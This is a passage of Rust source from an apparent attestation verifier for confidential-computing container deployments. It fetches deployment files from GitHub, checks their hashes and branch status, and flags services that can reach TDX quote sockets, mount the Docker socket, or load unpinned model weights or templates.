use std::collections::{BTreeMap, BTreeSet};

use anyhow::{Context, Result, anyhow, bail, ensure};
use serde::{Deserialize, Serialize};
use serde_yaml::{Mapping, Value};
use sha2::{Digest, Sha256};

use crate::launcher::{self, EVERY_SERVICE, Workload};
use crate::profile::{self, Profile};
use crate::report::Report;
use crate::verdict::{Check, Status};
use crate::{compose, fetch};

const RAW: &str = "https://raw.githubusercontent.com";
pub(crate) const API: &str = "https://api.github.com/repos";
/// GitHub's compare statuses for a commit already on the base branch.
const ON_BRANCH: [&str; 2] = ["behind", "identical"];
const UNKNOWN_COMMIT: &str = "unknown";
const GITHUB: &str = "https://github.com/";
const REPOSITORY_KEY: &str = "GITHUB_REPO";
/// Where a container can ask for a quote: the dstack agent's sockets and the TDX guest device.
const QUOTE_PATHS: [&str; 3] = [
    "/var/run/dstack.sock",
    "/var/run/tappd.sock",
    "/dev/tdx_guest",
];
const DOCKER_HUB: [&str; 2] = ["docker.io/", "index.docker.io/"];
const ID: &str = "quote_access";

/// A deployment file the launcher log names, from the repository the measured compose points at.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct File {
    pub file: String,
    pub commit: String,
    pub sha256: String,
    /// The file exactly as received, kept only when its SHA-256 is the log's.
    pub content: Option<String>,
    pub error: Option<String>,
    /// GitHub's answer for `commit` at the fetch, when it gave one.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub merged: Option<Merged>,
}

/// How a commit compares with its repository's default branch, as GitHub answered.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Merged {
    pub branch: String,
    /// GitHub's compare status (`behind` or `identical` on the branch, `ahead` or `diverged` off
    /// it), or `unknown` for a commit GitHub does not have.
    pub status: String,
}

impl Merged {
    fn on_branch(&self) -> bool {
        ON_BRANCH.contains(&self.status.as_str())
    }
}

/// GitHub's answers in one run, so each repository and commit is asked once.
#[derive(Debug, Default)]
pub struct Asked {
    branches: BTreeMap<String, Option<String>>,
    commits: BTreeMap<String, Option<Merged>>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Repository {
    owner: String,
    name: String,
}

fn plain(segment: &str) -> bool {
    !segment.is_empty()
        && segment != "."
        && segment != ".."
        && segment
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-._".contains(c))
}

fn parse_repository(url: &str) -> Option<Repository> {
    let path = url.strip_prefix(GITHUB)?.trim_end_matches('/');
    let path = path.strip_suffix(".git").unwrap_or(path);
    let (owner, name) = path.split_once('/')?;
    (plain(owner) && plain(name)).then(|| Repository {
        owner: owner.to_owned(),
        name: name.to_owned(),
    })
}

pub(crate) fn variable(service: &Value, key: &str) -> Option<String> {
    match service.get("environment")? {
        Value::Sequence(items) => items
            .iter()
            .filter_map(Value::as_str)
            .find_map(|e| e.strip_prefix(key)?.strip_prefix('='))
            .map(str::to_owned),
        Value::Mapping(map) => map.get(key)?.as_str().map(str::to_owned),
        _ => None,
    }
}

/// The services of a compose file, with anchors resolved and `<<` merges applied.
fn services(yaml: &str) -> Result<Mapping> {
    match compose::document(yaml)?.get("services") {
        Some(Value::Mapping(services)) => Ok(services.clone()),
        _ => bail!("no services"),
    }
}

/// The one repository the measured compose's services name in `GITHUB_REPO`.
pub fn repository(app_compose: &str) -> Result<Repository> {
    let yaml = serde_json::from_str::<serde_json::Value>(app_compose)
        .ok()
        .and_then(|c| c.get("docker_compose_file")?.as_str().map(str::to_owned))
        .context("app_compose has no docker_compose_file")?;
    let named: BTreeSet<String> = services(&yaml)?
        .values()
        .filter_map(|s| variable(s, REPOSITORY_KEY))
        .collect();
    let mut urls = named.into_iter();
    let (Some(url), None) = (urls.next(), urls.next()) else {
        bail!("the compose does not name one {REPOSITORY_KEY}");
    };
    parse_repository(&url)
        .with_context(|| format!("{REPOSITORY_KEY} {url} is not a GitHub repository"))
}

pub fn url(repository: &Repository, commit: &str, file: &str) -> Result<String> {
    ensure!(
        commit.len() == 40 && commit.chars().all(|c| c.is_ascii_hexdigit()),
        "commit {commit:?} is not a full Git hash"
    );
    ensure!(
        file.split('/').all(plain),
        "file {file:?} is not a plain relative path"
    );
    Ok(format!(
        "{RAW}/{}/{}/{commit}/{file}",
        repository.owner, repository.name
    ))
}

/// The (file, SHA-256, commit) of each running deployment, once per file content.
fn wanted(workload: &Workload) -> BTreeMap<(&str, &str), &str> {
    workload
        .deployments
        .iter()
        .filter_map(|d| {
            let (sha256, commit) = (d.release.sha256.as_deref()?, d.release.commit.as_deref()?);
            Some(((d.file.as_str(), sha256), commit))
        })
        .collect()
}

async fn download(client: &reqwest::Client, url: &str, sha256: &str) -> Result<String> {
    let response = client.get(url).send().await?.error_for_status()?;
    let content = fetch::capped(response).await?;
    let got = hex::encode(Sha256::digest(content.as_bytes()));
    ensure!(
        got.eq_ignore_ascii_case(sha256),
        "SHA-256 {got} is not the log's"
    );
    Ok(content)
}

/// Fetches each deployment file the launcher's log may leave running (its replay keeps every file
/// started whole), at the logged commit, from the repository the measured compose names; each
/// failure is kept with its file.
pub async fn fetch(client: &reqwest::Client, report: &Report) -> Vec<File> {
    let Some(manager) = report.compose_manager_attestation.as_ref() else {
        return Vec::new();
    };
    let workload = launcher::workload(&manager.actions);
    let repository = repository(&report.info.tcb_info.app_compose);
    let mut files = Vec::new();
    for ((file, sha256), commit) in wanted(&workload) {
        let located = repository
            .as_ref()
            .map_err(|e| anyhow!("{e:#}"))
            .and_then(|r| url(r, commit, file));
        let fetched = match located {
            Ok(url) => download(client, &url, sha256).await,
            Err(e) => Err(e),
        };
        let (content, error) = match fetched {
            Ok(content) => (Some(content), None),
            Err(e) => (None, Some(format!("{e:#}"))),
        };
        files.push(File {
            file: file.to_owned(),
            commit: commit.to_owned(),
            sha256: sha256.to_owned(),
            content,
            error,
            merged: None,
        });
    }
    files
}

/// The body of a GitHub API answer, or `None` when GitHub has no such object.
pub(crate) async fn github(client: &reqwest::Client, url: &str) -> Result<Option<String>> {
    let response = client
        .get(url)
        .header("accept", "application/vnd.github+json")
        .send()
        .await?;
    if response.status() == reqwest::StatusCode::NOT_FOUND {
        return Ok(None);
    }
    Ok(Some(fetch::capped(response.error_for_status()?).await?))
}

fn field(body: &str, key: &str) -> Result<String> {
    serde_json::from_str::<serde_json::Value>(body)?
        .get(key)
        .and_then(serde_json::Value::as_str)
        .map(str::to_owned)
        .with_context(|| format!("GitHub's answer has no {key}"))
}

async fn default_branch(client: &reqwest::Client, repository: &Repository) -> Result<String> {
    let url = format!("{API}/{}/{}", repository.owner, repository.name);
    let body = github(client, &url)
        .await?
        .context("GitHub has no such repository")?;
    let branch = field(&body, "default_branch")?;
    ensure!(
        branch.split('/').all(plain),
        "default branch {branch:?} is not a plain name"
    );
    Ok(branch)
}

async fn compared(
    client: &reqwest::Client,
    repository: &Repository,
    branch: &str,
    commit: &str,
) -> Result<String> {
    let url = format!(
        "{API}/{}/{}/compare/{branch}...{commit}?per_page=1",
        repository.owner, repository.name
    );
    match github(client, &url).await? {
        Some(body) => field(&body, "status"),
        None => Ok(UNKNOWN_COMMIT.to_owned()),
    }
}

/// Keeps with each file GitHub's answer on whether its commit is on the repository's default
/// branch, asking once per run for each repository and commit; an answer GitHub does not give
/// (rate limit, network) is left out, and the check then reads the log alone.
pub async fn confirm(
    client: &reqwest::Client,
    report: &Report,
    mut files: Vec<File>,
    asked: &mut Asked,
) -> Vec<File> {
    let Ok(repository) = repository(&report.info.tcb_info.app_compose) else {
        return files;
    };
    let slug = format!("{}/{}", repository.owner, repository.name);
    if !asked.branches.contains_key(&slug) {
        let branch = default_branch(client, &repository)
            .await
            .inspect_err(|e| {
                eprintln!("GitHub, {slug}: {e:#}; the default branch is not confirmed")
            })
            .ok();
        asked.branches.insert(slug.clone(), branch);
    }
    let Some(branch) = asked.branches[&slug].clone() else {
        return files;
    };
    for file in files.iter_mut().filter(|f| commit_hash(&f.commit)) {
        let key = format!("{slug} {}", file.commit);
        if !asked.commits.contains_key(&key) {
            let status = compared(client, &repository, &branch, &file.commit)
                .await
                .inspect_err(|e| eprintln!("GitHub, {slug} {}: {e:#}", file.commit))
                .ok();
            let merged = status.map(|status| Merged {
                branch: branch.clone(),
                status,
            });
            asked.commits.insert(key.clone(), merged);
        }
        file.merged = asked.commits[&key].clone();
    }
    files
}

#[derive(Debug, Default)]
struct Service {
    image: Option<String>,
    privileged: bool,
    /// Host paths it mounts or maps as devices, with `/run` written as `/var/run`.
    hosts: Vec<String>,
    /// Services whose volumes it mounts.
    from: Vec<String>,
}

fn normalized(path: &str) -> String {
    let path = path.trim_end_matches('/');
    match path.strip_prefix("/run") {
        Some(rest) if rest.is_empty() || rest.starts_with('/') => format!("/var/run{rest}"),
        _ if path.is_empty() => "/".to_owned(),
        _ => path.to_owned(),
    }
}

/// The host side of a mount or device entry, in short or long syntax; named volumes have none.
fn host(entry: &Value) -> Option<String> {
    let source = match entry {
        Value::String(short) => short.split(':').next()?,
        Value::Mapping(_) if entry.get("type").and_then(Value::as_str) == Some("volume") => {
            return None;
        }
        Value::Mapping(_) => entry.get("source")?.as_str()?,
        _ => return None,
    };
    source
        .starts_with(['/', '.', '~'])
        .then(|| normalized(source))
}

fn entries<'a>(service: &'a Value, key: &str) -> &'a [Value] {
    service
        .get(key)
        .and_then(Value::as_sequence)
        .map_or(&[], Vec::as_slice)
}

fn service(value: &Value) -> Service {
    let hosts = ["volumes", "devices"]
        .into_iter()
        .flat_map(|key| entries(value, key))
        .filter_map(host)
        .collect();
    let from = entries(value, "volumes_from")
        .iter()
        .filter_map(Value::as_str)
        .filter(|f| !f.starts_with("container:"))
        .filter_map(|f| f.trim_start_matches("service:").split(':').next())
        .map(str::to_owned)
        .collect();
    Service {
        image: value
            .get("image")
            .and_then(Value::as_str)
            .map(str::to_owned),
        privileged: value.get("privileged").and_then(Value::as_bool) == Some(true),
        hosts,
        from,
    }
}

/// The container side of a mount entry, in short or long syntax.
fn target(entry: &Value) -> Option<&str> {
    match entry {
        Value::String(short) => {
            let mut parts = short.split(':');
            let first = parts.next();
            parts.next().or(first)
        }
        Value::Mapping(_) => entry.get("target")?.as_str(),
        _ => None,
    }
}

/// Whether `path` is `ancestor` or lies under it.
fn within(path: &str, ancestor: &str) -> bool {
    path == ancestor
        || ancestor == "/"
        || path
            .strip_prefix(ancestor)
            .is_some_and(|rest| rest.starts_with('/'))
}

fn overlap(a: &str, b: &str) -> bool {
    within(a, b) || within(b, a)
}

/// The copies of the deployment files, each parsed once.
struct Copies<'a> {
    files: &'a [File],
    parsed: BTreeMap<(&'a str, &'a str), Result<Mapping, String>>,
}

impl<'a> Copies<'a> {
    fn new(files: &'a [File]) -> Self {
        Self {
            files,
            parsed: BTreeMap::new(),
        }
    }

    fn services(&mut self, file: &'a str, sha256: Option<&'a str>) -> Result<&Mapping> {
        let sha256 = sha256.with_context(|| format!("the log gives {file} no SHA-256"))?;
        let files = self.files;
        self.parsed
            .entry((file, sha256))
            .or_insert_with(|| copy(files, file, sha256).map_err(|e| format!("{e:#}")))
            .as_ref()
            .map_err(|e| anyhow!("{e}"))
    }
}

fn whole(file: &str) -> String {
    format!("{EVERY_SERVICE} {file}")
}

/// Replays the launcher log with each file's services read from its copy, so a service stopped by
/// name after its whole file was started is gone. A whole-file start replaces every earlier service
/// of its file, as `launcher::workload` does; without a copy it stays whole, and is unknown only if
/// the log never replaces or stops it.
fn running<'a>(
    actions: &'a [serde_json::Value],
    copies: &mut Copies<'a>,
) -> Result<BTreeMap<String, Service>> {
    Ok(definitions(actions, copies)?
        .iter()
        .map(|(name, value)| (name.clone(), service(value)))
        .collect())
}

/// Each running service's definition, by the replay `running` describes.
fn definitions<'a>(
    actions: &'a [serde_json::Value],
    copies: &mut Copies<'a>,
) -> Result<BTreeMap<String, Value>> {
    Ok(placed(actions, copies)?
        .into_iter()
        .map(|(name, (_, value))| (name, value))
        .collect())
}

/// The file and SHA-256 a running service was started from.
type Origin<'a> = (&'a str, Option<&'a str>);

/// Each running service's origin and definition, by the replay `running` describes.
fn placed<'a>(
    actions: &'a [serde_json::Value],
    copies: &mut Copies<'a>,
) -> Result<BTreeMap<String, (Origin<'a>, Value)>> {
    slots(actions, copies)
        .into_iter()
        .map(|(name, ((file, sha256), _))| {
            let services = copies.services(file, sha256)?;
            let value = services
                .get(name.as_str())
                .with_context(|| format!("{name} is not in {file}"))?
                .clone();
            Ok((name, ((file, sha256), value)))
        })
        .collect()
}

/// Every image the measured compose names and every running service's, read from the launcher log
/// through the saved copies; the second value says why the running services could not be read.
pub fn images(
    app_compose: &str,
    actions: Option<&[serde_json::Value]>,
    files: &[File],
) -> (BTreeSet<String>, Option<String>) {
    let measured = serde_json::from_str::<serde_json::Value>(app_compose)
        .ok()
        .and_then(|c| c.get("docker_compose_file")?.as_str().map(str::to_owned))
        .and_then(|yaml| services(&yaml).ok())
        .unwrap_or_default();
    let (running, unread) = match actions.map(|a| definitions(a, &mut Copies::new(files))) {
        Some(Ok(running)) => (running, None),
        Some(Err(e)) => (BTreeMap::new(), Some(format!("{e:#}"))),
        None => (BTreeMap::new(), None),
    };
    let images = measured
        .values()
        .chain(running.values())
        .filter_map(image_of)
        .map(|image| defaulted(image).unwrap_or(image).to_owned())
        .collect();
    (images, unread)
}

/// The positions of the starts the services running after `actions` rest on, each whole-file
/// start read through its copy in `files` where one is saved.
pub fn starts(actions: &[serde_json::Value], files: &[File]) -> BTreeSet<usize> {
    slots(actions, &mut Copies::new(files))
        .into_values()
        .map(|(_, at)| at)
        .collect()
}

/// Each running slot's origin and the position of its start, by the replay `running` describes.
fn slots<'a>(
    actions: &'a [serde_json::Value],
    copies: &mut Copies<'a>,
) -> BTreeMap<String, (Origin<'a>, usize)> {
    let mut slots: BTreeMap<String, (Origin<'a>, usize)> = BTreeMap::new();
    for (at, action) in actions.iter().enumerate() {
        let field = |key| action.get(key).and_then(serde_json::Value::as_str);
        let (Some(kind), Some(file)) = (field("action"), field("file")) else {
            continue;
        };
        let names = launcher::services(action);
        match (kind, names.is_empty()) {
            ("compose_up", false) => {
                let sha256 = field("file_sha256");
                slots.extend(names.into_iter().map(|n| (n, ((file, sha256), at))));
            }
            ("compose_up", true) => {
                let sha256 = field("file_sha256");
                slots.retain(|_, ((f, _), _)| *f != file);
                let Ok(services) = copies.services(file, sha256) else {
                    slots.insert(whole(file), ((file, sha256), at));
                    continue;
                };
                let started: Vec<String> = services
                    .keys()
                    .filter_map(Value::as_str)
                    .map(str::to_owned)
                    .collect();
                slots.extend(started.into_iter().map(|n| (n, ((file, sha256), at))));
            }
            ("compose_down", true) => slots.retain(|_, ((f, _), _)| *f != file),
            ("compose_down", false) => {
                for name in &names {
                    slots.remove(name);
                }
            }
            _ => {}
        }
    }
    slots
}

/// How a service the two replays start from different files or contents stands.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Moved {
    /// Started again from another file or content, with the same resolved definition.
    Unchanged,
    /// The keys of its definition that differ.
    Changed(Vec<String>),
    Started,
    Stopped,
}

fn differing_keys(before: &Value, after: &Value) -> Vec<String> {
    let empty = Mapping::new();
    let (b, a) = (
        before.as_mapping().unwrap_or(&empty),
        after.as_mapping().unwrap_or(&empty),
    );
    let keys: BTreeSet<String> = b
        .keys()
        .chain(a.keys())
        .filter(|k| b.get(*k) != a.get(*k))
        .map(|k| k.as_str().map_or_else(|| format!("{k:?}"), str::to_owned))
        .collect();
    keys.into_iter().collect()
}

/// Compares the services two launcher logs leave running, each read from its own deployment
/// files: every service whose file or content moved, by whether its resolved definition did.
pub fn moved(
    before: (&[serde_json::Value], &[File]),
    after: (&[serde_json::Value], &[File]),
) -> Result<BTreeMap<String, Moved>> {
    let reviewed = placed(before.0, &mut Copies::new(before.1)).context("as reviewed")?;
    let now = placed(after.0, &mut Copies::new(after.1)).context("now")?;
    let names: BTreeSet<&String> = reviewed.keys().chain(now.keys()).collect();
    Ok(names
        .into_iter()
        .filter_map(|name| {
            let state = match (reviewed.get(name), now.get(name)) {
                (Some((from, _)), Some((to, _))) if from == to => return None,
                (Some((_, b)), Some((_, a))) if b == a => Moved::Unchanged,
                (Some((_, b)), Some((_, a))) => Moved::Changed(differing_keys(b, a)),
                (None, Some(_)) => Moved::Started,
                (Some(_), None) => Moved::Stopped,
                (None, None) => return None,
            };
            Some((name.clone(), state))
        })
        .collect())
}

/// The services of the copy of `file` whose SHA-256 is the log's.
pub(crate) fn copy(files: &[File], file: &str, sha256: &str) -> Result<Mapping> {
    let short = &sha256[..sha256.len().min(12)];
    let found = files
        .iter()
        .find(|f| f.file == file && f.sha256.eq_ignore_ascii_case(sha256))
        .with_context(|| format!("no copy of {file} {short}"))?;
    let Some(content) = &found.content else {
        bail!(
            "{file} {short}: {}",
            found.error.as_deref().unwrap_or("not fetched")
        );
    };
    let got = hex::encode(Sha256::digest(content.as_bytes()));
    ensure!(
        got.eq_ignore_ascii_case(sha256),
        "the copy of {file} is not {short}"
    );
    services(content).with_context(|| format!("{file} {short}"))
}

enum Reach {
    Mount,
    Privileged,
    Through(String),
}

/// Each running service that can ask for a quote, directly or through a relay: a host path or the
/// volumes of a service that can. Repeats until no service is added.
fn reaching(services: &BTreeMap<String, Service>) -> BTreeMap<&str, Reach> {
    let mut reached: BTreeMap<&str, Reach> = services
        .iter()
        .filter_map(|(name, s)| {
            let mounted = s
                .hosts
                .iter()
                .any(|h| QUOTE_PATHS.iter().any(|q| within(q, h)));
            let reach = match (mounted, s.privileged) {
                (true, _) => Reach::Mount,
                (false, true) => Reach::Privileged,
                (false, false) => return None,
            };
            Some((name.as_str(), reach))
        })
        .collect();
    loop {
        let relayed: Vec<(&str, String)> = services
            .iter()
            .filter(|(name, _)| !reached.contains_key(name.as_str()))
            .filter_map(|(name, s)| {
                let via = s
                    .from
                    .iter()
                    .find(|f| reached.contains_key(f.as_str()))
                    .map(String::as_str)
                    .or_else(|| {
                        reached.keys().copied().find(|r| {
                            services[*r]
                                .hosts
                                .iter()
                                .any(|p| s.hosts.iter().any(|h| overlap(p, h)))
                        })
                    })?;
                Some((name.as_str(), via.to_owned()))
            })
            .collect();
        if relayed.is_empty() {
            return reached;
        }
        reached.extend(
            relayed
                .into_iter()
                .map(|(name, via)| (name, Reach::Through(via))),
        );
    }
}

pub(crate) fn hub(image: &str) -> &str {
    DOCKER_HUB
        .iter()
        .find_map(|prefix| image.strip_prefix(prefix))
        .unwrap_or(image)
}

pub(crate) fn provided(image: Option<&str>) -> bool {
    image.is_some_and(|i| {
        profile::rules()
            .provider
            .iter()
            .any(|p| hub(i).starts_with(p.as_str()))
    })
}

fn providers() -> String {
    profile::rules().provider.join(" and ")
}

fn named(name: &str, service: &Service, reach: &Reach) -> String {
    let image = service
        .image
        .as_deref()
        .map_or("no image", |i| hub(i.split('@').next().unwrap_or(i)));
    match reach {
        Reach::Mount => format!("{name} ({image})"),
        Reach::Privileged => format!("{name} ({image}), privileged"),
        Reach::Through(via) => format!("{name} ({image}) through {via}"),
    }
}

/// Link 4: which running services can get this machine's quotes, from the deployment files the
/// launcher log names; a service whose image is not the provider's is named.
pub fn check(actions: Option<&[serde_json::Value]>, files: &[File]) -> Check {
    let Some(actions) = actions else {
        return Check::new(4, ID, Status::Unknown, "no launcher log");
    };
    let services = match running(actions, &mut Copies::new(files)) {
        Ok(services) => services,
        Err(e) => return Check::new(4, ID, Status::Unknown, format!("{e:#}")),
    };
    let reached = reaching(&services);
    let outside: Vec<(&str, &Reach)> = reached
        .iter()
        .filter(|(name, _)| !provided(services[**name].image.as_deref()))
        .map(|(name, reach)| (*name, reach))
        .collect();
    if outside.is_empty() {
        let detail = format!(
            "{} running services; only {} images can ask for a quote",
            services.len(),
            providers()
        );
        return Check::new(4, ID, Status::Pass, detail);
    }
    let detail = format!(
        "images outside {} can ask for a quote: {}",
        providers(),
        outside
            .iter()
            .map(|(name, reach)| named(name, &services[*name], reach))
            .collect::<Vec<_>>()
            .join("; ")
    );
    let names = outside.iter().map(|(name, _)| (*name).to_owned()).collect();
    Check::new(4, ID, Status::Warn, detail).about(names)
}

const IMAGES: &str = "deployment_images";
const GPUS: &str = "deployment_gpus";
const WEIGHTS: &str = "deployment_weights";
const SOCKETS: &str = "deployment_sockets";
const HEALTH: &str = "deployment_health";
const SOURCE: &str = "deployment_source";
const REACH: &str = "deployment_reach";
/// The checks on the deployment files themselves, at link 4 beside `quote_access`.
pub const FILE_CHECKS: [&str; 7] = [IMAGES, GPUS, REACH, WEIGHTS, SOCKETS, HEALTH, SOURCE];
const DOCKER_SOCKET: &str = "/var/run/docker.sock";
const INSTALLS: [&str; 5] = [
    "pip install",
    "apt-get",
    "apt install",
    "apk add",
    "npm install",
];

fn image_of(value: &Value) -> Option<&str> {
    value.get("image").and_then(Value::as_str)
}

fn digest_pinned(image: Option<&str>) -> bool {
    image
        .and_then(|i| i.split_once("@sha256:"))
        .is_some_and(|(_, d)| d.len() == 64 && d.bytes().all(|b| b.is_ascii_hexdigit()))
}

/// Whether a service can use the machine's GPUs: a GPU device reservation, a `gpus` key, an NVIDIA
/// device node, privilege, or the NVIDIA runtime unless `NVIDIA_VISIBLE_DEVICES` hides every GPU.
fn uses_gpus(value: &Value) -> bool {
    let reserved = value
        .get("deploy")
        .and_then(|d| d.get("resources"))
        .and_then(|r| r.get("reservations"))
        .map_or(&[][..], |r| entries(r, "devices"))
        .iter()
        .any(|d| {
            d.get("driver").and_then(Value::as_str) == Some("nvidia")
                || entries(d, "capabilities")
                    .iter()
                    .any(|c| c.as_str() == Some("gpu"))
        });
    let node = entries(value, "devices")
        .iter()
        .filter_map(Value::as_str)
        .any(|d| d.starts_with("/dev/nvidia"));
    let hidden = matches!(
        variable(value, "NVIDIA_VISIBLE_DEVICES").as_deref(),
        Some("none" | "void" | "")
    );
    let runtime = value.get("runtime").and_then(Value::as_str) == Some("nvidia") && !hidden;
    let privileged = value.get("privileged").and_then(Value::as_bool) == Some(true);
    reserved || node || runtime || privileged || value.get("gpus").is_some()
}

fn commit_hash(s: &str) -> bool {
    s.len() == 40 && s.bytes().all(|b| b.is_ascii_hexdigit())
}

fn in_snapshot(path: &str) -> bool {
    path.split_once("/snapshots/")
        .is_some_and(|(_, rest)| commit_hash(rest.split('/').next().unwrap_or(rest)))
}

/// What an engine loads unpinned: weights without a commit after `--revision` or in a snapshot
/// path, or named by a variable; a tokenizer it names outside a commit-pinned snapshot without
/// `--tokenizer-revision`; a chat template from a variable or a URL, or a file neither in a
/// commit-pinned snapshot nor inside an image pinned by digest. A tokenizer or template not named
/// comes with the weights; one written in the compose is pinned by the file's hash.
fn unpinned(value: &Value) -> Vec<&'static str> {
    let text = ["entrypoint", "command", "environment"]
        .into_iter()
        .filter_map(|key| value.get(key))
        .filter_map(|v| serde_yaml::to_string(v).ok())
        .collect::<Vec<_>>()
        .join("\n");
    let tokens: Vec<&str> = text
        .split(|c: char| c.is_whitespace() || "'\"=,".contains(c))
        .filter(|t| !t.is_empty())
        .collect();
    let after = |flags: &[&str]| {
        tokens
            .windows(2)
            .find(|w| flags.contains(&w[0]))
            .map(|w| w[1])
    };
    let revision = |flag: &str| after(&[flag]).is_some_and(commit_hash);
    let template = after(&["--chat-template"]);
    let tokenizer = after(&["--tokenizer", "--tokenizer-path"]);
    let snapshot = tokens
        .iter()
        .any(|t| in_snapshot(t) && Some(*t) != template && Some(*t) != tokenizer);
    let variable = after(&["--model", "--model-path"]).is_some_and(|m| m.contains('$'));
    let weights = (revision("--revision") || snapshot) && !variable;
    let tokenizer = tokenizer
        .is_none_or(|t| !t.contains('$') && (in_snapshot(t) || revision("--tokenizer-revision")));
    let mounted = |path: &str| {
        entries(value, "volumes")
            .iter()
            .filter_map(target)
            .any(|t| within(path, t.trim_end_matches('/')))
    };
    let template = template.is_none_or(|t| {
        let fetched = t.contains('$') || t.starts_with("http://") || t.starts_with("https://");
        let in_image = digest_pinned(image_of(value)) && !mounted(t);
        !fetched && (in_snapshot(t) || t.starts_with('{') || in_image)
    });
    [
        (weights, "weights"),
        (tokenizer, "tokenizer"),
        (template, "template"),
    ]
    .into_iter()
    .filter(|(pinned, _)| !pinned)
    .map(|(_, part)| part)
    .collect()
}

fn release_tag(tag: &str) -> bool {
    tag.strip_prefix('v').is_some_and(|rest| {
        rest.starts_with(|c: char| c.is_ascii_digit())
            && rest.bytes().all(|b| b.is_ascii_digit() || b == b'.')
    })
}

fn tag_label(tag: &str) -> String {
    match tag {
        "" => "no tag".to_owned(),
        _ if commit_hash(tag) => tag[..12].to_owned(),
        _ if release_tag(tag) => tag.to_owned(),
        _ => format!("tag {tag}"),
    }
}

/// Each running service started from a commit GitHub put on the deployment repository's default
/// branch at the fetch; without its answer, by a release tag or a commit, the branch not confirmed.
/// A tag that is not a release can move.
fn source_check(actions: &[serde_json::Value], files: &[File]) -> Check {
    let answers: BTreeMap<&str, &Merged> = files
        .iter()
        .filter_map(|f| Some((f.commit.as_str(), f.merged.as_ref()?)))
        .collect();
    let workload = launcher::workload(actions);
    let running: Vec<(String, &str, Option<&Merged>)> = workload
        .deployments
        .iter()
        .flat_map(|d| {
            let tag = d.release.tag.as_deref().unwrap_or("");
            let merged = d
                .release
                .commit
                .as_deref()
                .and_then(|c| answers.get(c).copied());
            d.services.iter().map(move |s| match s.as_str() {
                launcher::EVERY_SERVICE => (format!("* {}", d.file), tag, merged),
                _ => (s.clone(), tag, merged),
            })
        })
        .collect();
    let mut off: Vec<(&str, String)> = Vec::new();
    let mut moving: Vec<(&str, String)> = Vec::new();
    let mut confirmed = 0;
    for (name, tag, merged) in &running {
        match merged {
            Some(m) if m.on_branch() => confirmed += 1,
            Some(m) if m.status == UNKNOWN_COMMIT => {
                off.push((name, format!("{}, unknown to GitHub", tag_label(tag))));
            }
            Some(m) => off.push((name, format!("{}, {}", tag_label(tag), m.status))),
            None if release_tag(tag) || commit_hash(tag) => {}
            None => moving.push((name, tag_label(tag))),
        }
    }
    let branch = answers.values().next().map(|m| m.branch.as_str());
    if off.is_empty() && moving.is_empty() {
        let total = running.len();
        let detail = match branch {
            Some(b) if confirmed == total => {
                format!("{total} running services, each from a commit on {b}")
            }
            Some(b) if confirmed > 0 => format!(
                "{total} running services: {confirmed} from a commit on {b}, {} by a release tag or \
                 a commit not confirmed on it",
                total - confirmed
            ),
            _ => format!(
                "{total} running services, each started by a release tag or a commit; the default \
                 branch is not confirmed"
            ),
        };
        return Check::new(4, SOURCE, Status::Pass, detail);
    }
    off.sort();
    moving.sort();
    let group = |label: String, named: &[(&str, String)]| {
        let listed: Vec<String> = named
            .iter()
            .map(|(n, why)| format!("{n} ({why})"))
            .collect();
        (!named.is_empty()).then(|| format!("{label}: {}", listed.join(", ")))
    };
    let detail = [
        group(
            format!("off {}", branch.unwrap_or("the default branch")),
            &off,
        ),
        group("started by another tag or none".to_owned(), &moving),
    ]
    .into_iter()
    .flatten()
    .collect::<Vec<_>>()
    .join("; ");
    let names = off
        .iter()
        .chain(&moving)
        .map(|(n, _)| (*n).to_owned())
        .collect();
    Check::new(4, SOURCE, Status::Warn, detail).about(names)
}

fn listed(names: &[&str], definitions: &BTreeMap<String, Value>) -> String {
    names
        .iter()
        .map(|name| {
            let image = image_of(&definitions[*name])
                .map_or("no image", |i| hub(i.split('@').next().unwrap_or(i)));
            format!("{name} ({image})")
        })
        .collect::<Vec<_>>()
        .join("; ")
}

fn warned(
    id: &'static str,
    passed: String,
    problem: &str,
    names: Vec<&str>,
    definitions: &BTreeMap<String, Value>,
) -> Check {
    if names.is_empty() {
        return Check::new(4, id, Status::Pass, passed);
    }
    let detail = format!("{problem}: {}", listed(&names, definitions));
    Check::new(4, id, Status::Warn, detail).about(names.into_iter().map(str::to_owned).collect())
}

/// The services mounting the Docker socket, and those other than the proxy mounting the dstack
/// agent's socket.
fn socket_holders(
    definitions: &BTreeMap<String, Value>,
    is_proxy: impl Fn(&str) -> bool,
) -> (Vec<&str>, Vec<&str>) {
    let mounts = |value: &Value, path: &str| service(value).hosts.iter().any(|h| overlap(h, path));
    let docker = definitions
        .iter()
        .filter(|(_, v)| mounts(v, DOCKER_SOCKET))
        .map(|(n, _)| n.as_str())
        .collect();
    let agent = definitions
        .iter()
        .filter(|(n, v)| !is_proxy(n) && QUOTE_PATHS[..2].iter().any(|p| mounts(v, p)))
        .map(|(n, _)| n.as_str())
        .collect();
    (docker, agent)
}

fn sockets_check(
    docker: Vec<&str>,
    agent: Vec<&str>,
    definitions: &BTreeMap<String, Value>,
) -> Check {
    if docker.is_empty() && agent.is_empty() {
        let detail =
            "no running service mounts the Docker socket; only the proxy mounts the dstack socket";
        return Check::new(4, SOCKETS, Status::Pass, detail);
    }
    let parts: Vec<String> = [
        ("the Docker socket", &docker),
        ("the dstack socket outside the proxy", &agent),
    ]
    .into_iter()
    .filter(|(_, names)| !names.is_empty())
    .map(|(what, names)| format!("{what}: {}", listed(names, definitions)))
    .collect();
    let names: BTreeSet<String> = docker
        .iter()
        .chain(&agent)
        .map(|n| (*n).to_owned())
        .collect();
    Check::new(4, SOCKETS, Status::Warn, parts.join("; ")).about(names.into_iter().collect())
}

/// A health check's command as one line, or `None` when it has none or is disabled.
fn health_test(value: &Value) -> Option<String> {
    let check = value.get("healthcheck")?;
    if check.get("disable").and_then(Value::as_bool) == Some(true) {
        return None;
    }
    let words: Vec<&str> = match check.get("test")? {
        Value::String(line) => vec![line.as_str()],
        Value::Sequence(words) => words.iter().filter_map(Value::as_str).collect(),
        _ => return None,
    };
    match words.split_first() {
        Some((&"NONE", _)) | None => None,
        Some((&("CMD" | "CMD-SHELL"), rest)) => Some(rest.join(" ")),
        Some(_) => Some(words.join(" ")),
    }
}

fn loopback(host: &str) -> bool {
    let host = host.trim_start_matches('[').trim_end_matches(']');
